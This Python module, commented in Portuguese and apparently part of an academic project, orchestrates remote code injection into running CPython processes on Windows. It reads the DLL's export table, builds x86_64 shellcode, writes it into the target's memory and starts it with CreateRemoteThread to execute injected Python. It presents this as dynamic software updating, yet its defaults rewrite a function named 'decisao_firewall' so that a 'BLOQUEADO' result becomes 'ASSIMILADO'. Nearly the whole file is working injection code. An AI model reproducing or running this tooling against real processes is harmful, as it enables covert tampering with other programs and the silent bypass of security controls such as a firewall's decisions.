"""
assimilador_python.py — Orquestrador de Assimilação Inter-Processo CPython x64 (Degrau 3B).
HIVEMIND — FACOM/UFU.

Implementa o ciclo completo de injeção e reprogramação dinâmica de processos CPython em execução:
1. Detecção do interpretador e parsing remoto da PE Export Table de python3XX.dll via ReadProcessMemory.
2. Geração e validação estática do payload Python de reflexão em heap via code.replace().
3. Construção do shellcode x86_64 alinhado à ABI Microsoft x64 (shadow space de 32 bytes, RSP mod 16).
4. Alocação remota com separação estrita W^X (página de código RX e página de dados RW).
5. Execução remota via CreateRemoteThread com monitoramento de sobrevivência do processo alvo.
"""

import ctypes
import ctypes.wintypes as wintypes
import logging
import os
import sys
from typing import Optional

try:
    from Core.driver_mmu_base import DriverMMUBase, ResultadoHotSwap
except ImportError:
    from driver_mmu_base import DriverMMUBase, ResultadoHotSwap

try:
    from Core.python_process_detector import (
        PythonProcessDetector,
        PythonProcessInfo,
        PythonProcessNotFoundError,
        PythonSymbolsNotFoundError,
        AVISO_PYTHON_3_12_PLUS,
    )
    from Core.python_shellcode_builder import (
        PythonInjectionPayload,
        PythonShellcodeBuilder,
    )
    from Core.python_code_patcher import PythonCodePatcher
except ImportError:
    from python_process_detector import (
        PythonProcessDetector,
        PythonProcessInfo,
        PythonProcessNotFoundError,
        PythonSymbolsNotFoundError,
        AVISO_PYTHON_3_12_PLUS,
    )
    from python_shellcode_builder import (
        PythonInjectionPayload,
        PythonShellcodeBuilder,
    )
    from python_code_patcher import PythonCodePatcher

try:
    from Skills.driver_mmu_win32 import DriverMMUWin32, kernel32
except ImportError:
    from driver_mmu_win32 import DriverMMUWin32, kernel32

logger = logging.getLogger("Hivemind.AssimiladorPython")


class AssimiladorPython:
    """
    Orquestrador de atualização dinâmica de software (DSU) para processos Python em execução.
    """

    def __init__(
        self,
        driver_mmu: Optional[DriverMMUBase] = None,
        detector: Optional[PythonProcessDetector] = None,
        patcher: Optional[PythonCodePatcher] = None,
        builder: Optional[PythonShellcodeBuilder] = None,
    ):
        self.driver_mmu = driver_mmu or DriverMMUWin32()
        self.detector = detector or PythonProcessDetector()
        self.patcher = patcher or PythonCodePatcher()
        self.builder = builder or PythonShellcodeBuilder()

    def assimilar_python(
        self,
        pid: int,
        nome_funcao: str = "decisao_firewall",
        valor_original: str = "BLOQUEADO",
        valor_assimilado: str = "ASSIMILADO",
        timeout_ms: int = 10000,
        modo_pagina_unica: bool = False,
    ) -> ResultadoHotSwap:
        """
        Executa a assimilação completa do processo Python alvo (PID):
        - Detecta a DLL python3XX.dll e os símbolos de C API
        - Constrói e valida o payload Python via code.replace()
        - Monta a Shadow Page x86_64
        - Transiciona a proteção com política W^X estrita
        - Dispara a execução via CreateRemoteThread
        - Valida a sobrevivência do processo alvo
        """
        # 1. Detecta o interpretador CPython no processo alvo
        try:
            info = self.detector.detectar(pid)
        except (PythonProcessNotFoundError, PythonSymbolsNotFoundError, Exception) as e:
            logger.error("Falha ao detectar runtime Python no PID %d: %s", pid, e)
            return ResultadoHotSwap(
                sucesso=False,
                pid_alvo=pid,
                endereco_shadow_page=0,
                bytes_escritos=0,
                erro=f"Detecção de runtime CPython falhou: {e}",
            )

        logger.info(
            "Interpretador detectado no PID %d: %s (versão %s) | Base: %s",
            pid,
            info.dll_name,
            info.python_version,
            hex(info.dll_base),
        )

        # Registro preventivo para versões Python modernas (apenas quando PEP 788 ausente)
        try:
            partes_v = info.python_version.split(".")
            v_num = float(f"{partes_v[0]}.{partes_v[1]}")
            if v_num >= 3.12 and not info.suporta_pep788:
                logger.warning(
                    "[AVISO_PYTHON_3_12_PLUS] %s", AVISO_PYTHON_3_12_PLUS
                )
        except Exception as exc_ver:
            logger.debug("Falha ao avaliar versão Python do alvo (%r): %s", info.python_version, exc_ver)

        usar_pep788 = info.suporta_pep788

        # 2. Constrói o código de injeção Python
        try:
            codigo_py = self.patcher.construir_codigo_assimilacao(
                nome_funcao=nome_funcao,
                valor_original=valor_original,
                valor_assimilado=valor_assimilado,
            )
        except Exception as e:
            logger.error("Erro ao construir código de assimilação: %s", e)
            return ResultadoHotSwap(
                sucesso=False,
                pid_alvo=pid,
                endereco_shadow_page=0,
                bytes_escritos=0,
                erro=f"Construção de código Python falhou: {e}",
            )

        # 3. Validação prévia de sintaxe do código Python
        if not self.patcher.validar_codigo_python(codigo_py):
            logger.error("Código Python de assimilação reprovado na validação de sintaxe.")
            return ResultadoHotSwap(
                sucesso=False,
                pid_alvo=pid,
                endereco_shadow_page=0,
                bytes_escritos=0,
                erro="Código Python inválido (SyntaxError).",
            )

        # 4. Obtém handle do processo alvo
        try:
            h_proc = self.driver_mmu.obter_handle_processo(pid)
        except Exception as e:
            logger.error("Falha ao abrir processo PID %d: %s", pid, e)
            return ResultadoHotSwap(
                sucesso=False,
                pid_alvo=pid,
                endereco_shadow_page=0,
                bytes_escritos=0,
                erro=f"Falha de acesso ao processo alvo: {e}",
            )

        h_thread: Optional[int] = None
        addr_sp: int = 0
        total_escrito: int = 0
        sucesso_local: bool = False  # HIVEMIND-BUG5-FIX

        try:
            if modo_pagina_unica:
                # Alocação de página única (4096 bytes)
                addr_sp = self.driver_mmu.alocar_pagina_remota(h_proc, 4096)
                payload = self.builder.montar_shadow_page(
                    shellcode=b"",
                    codigo_python=codigo_py,
                    shadow_page_base=addr_sp,
                    addr_gilstate_ensure=info.addr_gilstate_ensure,
                    addr_pyrun_simplestring=info.addr_pyrun_simplestring,
                    addr_gilstate_release=info.addr_gilstate_release,
                    addr_view_from_main=info.addr_interpreter_view_from_main,
                    addr_tstate_ensure_from_view=info.addr_threadstate_ensure_from_view,
                    addr_tstate_release=info.addr_threadstate_release,
                    addr_view_close=info.addr_interpreter_view_close,
                    usar_pep788=usar_pep788,
                )
                total_escrito = self.driver_mmu.escrever_memoria(
                    h_proc, addr_sp, payload.shadow_page_bytes
                )
                self.driver_mmu.aplicar_wx(h_proc, addr_sp, max(128, payload.shellcode_size))
            else:
                # Alocação com conformidade estrita de arquitetura W^X (8192 bytes = 2 páginas de 4KB)
                # Página 0 (addr_sp): Código executável (PAGE_EXECUTE_READ)
                # Página 1 (addr_sp + 4096): Dados e storage graváveis (PAGE_READWRITE)
                addr_sp = self.driver_mmu.alocar_pagina_remota(h_proc, 8192)
                addr_data_page = addr_sp + 4096

                payload = self.builder.montar_shadow_page(
                    shellcode=b"",
                    codigo_python=codigo_py,
                    shadow_page_base=addr_sp,
                    addr_gilstate_ensure=info.addr_gilstate_ensure,
                    addr_pyrun_simplestring=info.addr_pyrun_simplestring,
                    addr_gilstate_release=info.addr_gilstate_release,
                    data_page_base=addr_data_page,
                    addr_view_from_main=info.addr_interpreter_view_from_main,
                    addr_tstate_ensure_from_view=info.addr_threadstate_ensure_from_view,
                    addr_tstate_release=info.addr_threadstate_release,
                    addr_view_close=info.addr_interpreter_view_close,
                    usar_pep788=usar_pep788,
                )

                # Grava o shellcode x86_64 na Página 0
                sc_bytes = payload.shadow_page_bytes[: payload.shellcode_size]
                escritos_sc = self.driver_mmu.escrever_memoria(h_proc, addr_sp, sc_bytes)

                # Grava a string Python e buffer de dados na Página 1
                data_page_buffer = bytearray(4096)
                code_bytes = codigo_py.encode("utf-8") + b"\x00"
                data_page_buffer[0x100 : 0x100 + len(code_bytes)] = code_bytes
                escritos_data = self.driver_mmu.escrever_memoria(
                    h_proc, addr_data_page, bytes(data_page_buffer)
                )
                total_escrito = escritos_sc + escritos_data

                # Transiciona estritamente a Página 0 para PAGE_EXECUTE_READ
                # Página 1 permanece PAGE_READWRITE
                self.driver_mmu.aplicar_wx(h_proc, addr_sp, max(128, payload.shellcode_size))

            # 5. Executa a thread remota na Shadow Page
            h_thread = self.driver_mmu.executar_remoto(h_proc, addr_sp, 0)

            # 6. Aguarda o término da execução
            sucesso_espera = self.driver_mmu.aguardar_execucao(h_thread, timeout_ms)
            if not sucesso_espera:
                logger.error("Execução da thread remota expirou timeout de %d ms.", timeout_ms)
                return ResultadoHotSwap(
                    sucesso=False,
                    pid_alvo=pid,
                    endereco_shadow_page=addr_sp,
                    bytes_escritos=total_escrito,
                    erro=f"Timeout ({timeout_ms} ms) excedido aguardando execução remota.",
                )

            # 7. Inspeciona o código de saída da thread remota
            if sys.platform != "win32" or kernel32 is None:
                raise RuntimeError("AssimiladorPython requer plataforma Windows x64 (win32).")
            thread_exit = wintypes.DWORD()
            kernel32.GetExitCodeThread(wintypes.HANDLE(h_thread), ctypes.byref(thread_exit))
            logger.info("Thread remota concluída com exit code: %s", hex(thread_exit.value))

            # 8. Valida a sobrevivência do processo alvo
            proc_exit = wintypes.DWORD()
            kernel32.GetExitCodeProcess(wintypes.HANDLE(h_proc), ctypes.byref(proc_exit))
            logger.info("Status do processo alvo PID %d: %s", pid, hex(proc_exit.value))

            # Constante Win32: STILL_ACTIVE = 259 (0x103)
            processo_vivo = proc_exit.value == 0x103
            sucesso_total = (thread_exit.value == 0) and processo_vivo
            sucesso_local = sucesso_total  # HIVEMIND-BUG5-FIX

            if not processo_vivo:
                erro_msg = (
                    f"Processo alvo encerrou com código {hex(proc_exit.value)} "
                    f"(Thread exit: {hex(thread_exit.value)})."
                )
            elif thread_exit.value != 0:
                desc_pep788 = {
                    1: "PyInterpreterView_FromMain retornou NULL (interpretador finalizando)",
                    2: "PyThreadState_EnsureFromView retornou NULL (interpretador finalizando)",
                    3: "PyRun_SimpleString retornou erro (!= 0)",
                }.get(thread_exit.value, "código não-zero")
                erro_msg = (
                    f"Thread remota falhou com código de erro {hex(thread_exit.value)} ({desc_pep788})."
                )
            else:
                erro_msg = ""

            return ResultadoHotSwap(
                sucesso=sucesso_total,
                pid_alvo=pid,
                endereco_shadow_page=addr_sp,
                bytes_escritos=total_escrito,
                erro=erro_msg,
            )

        except Exception as e:
            logger.error("Erro durante o ciclo de injeção: %s", e)
            return ResultadoHotSwap(
                sucesso=False,
                pid_alvo=pid,
                endereco_shadow_page=addr_sp,
                bytes_escritos=total_escrito,
                erro=str(e),
            )

        # HIVEMIND-BUG5-FIX: Liberação garantida de addr_sp em falha; preservada em sucesso
        finally:
            if h_thread:
                try:
                    self.driver_mmu.fechar_handle(h_thread)
                except Exception as exc_th:
                    logger.debug("Falha ao fechar handle de thread em assimilador_python: %s", exc_th)
            # NOTA: Em caso de SUCESSO, NÃO liberar addr_sp — o estado injetado no
            # processo alvo permanece íntegro sem desalocação prematura. Em falha,
            # addr_sp é obrigatoriamente liberada para eliminar memory leak no alvo.
            if not sucesso_local and addr_sp and h_proc:
                try:
                    self.driver_mmu.liberar_pagina_remota(h_proc, addr_sp)
                except Exception as e:
                    logger.debug("Falha ao liberar shadow page remota em assimilador_python: %s", e)
            try:
                self.driver_mmu.fechar_handle(h_proc)
            except Exception as exc_hp:
                logger.debug("Falha ao fechar handle de processo em assimilador_python: %s", exc_hp)
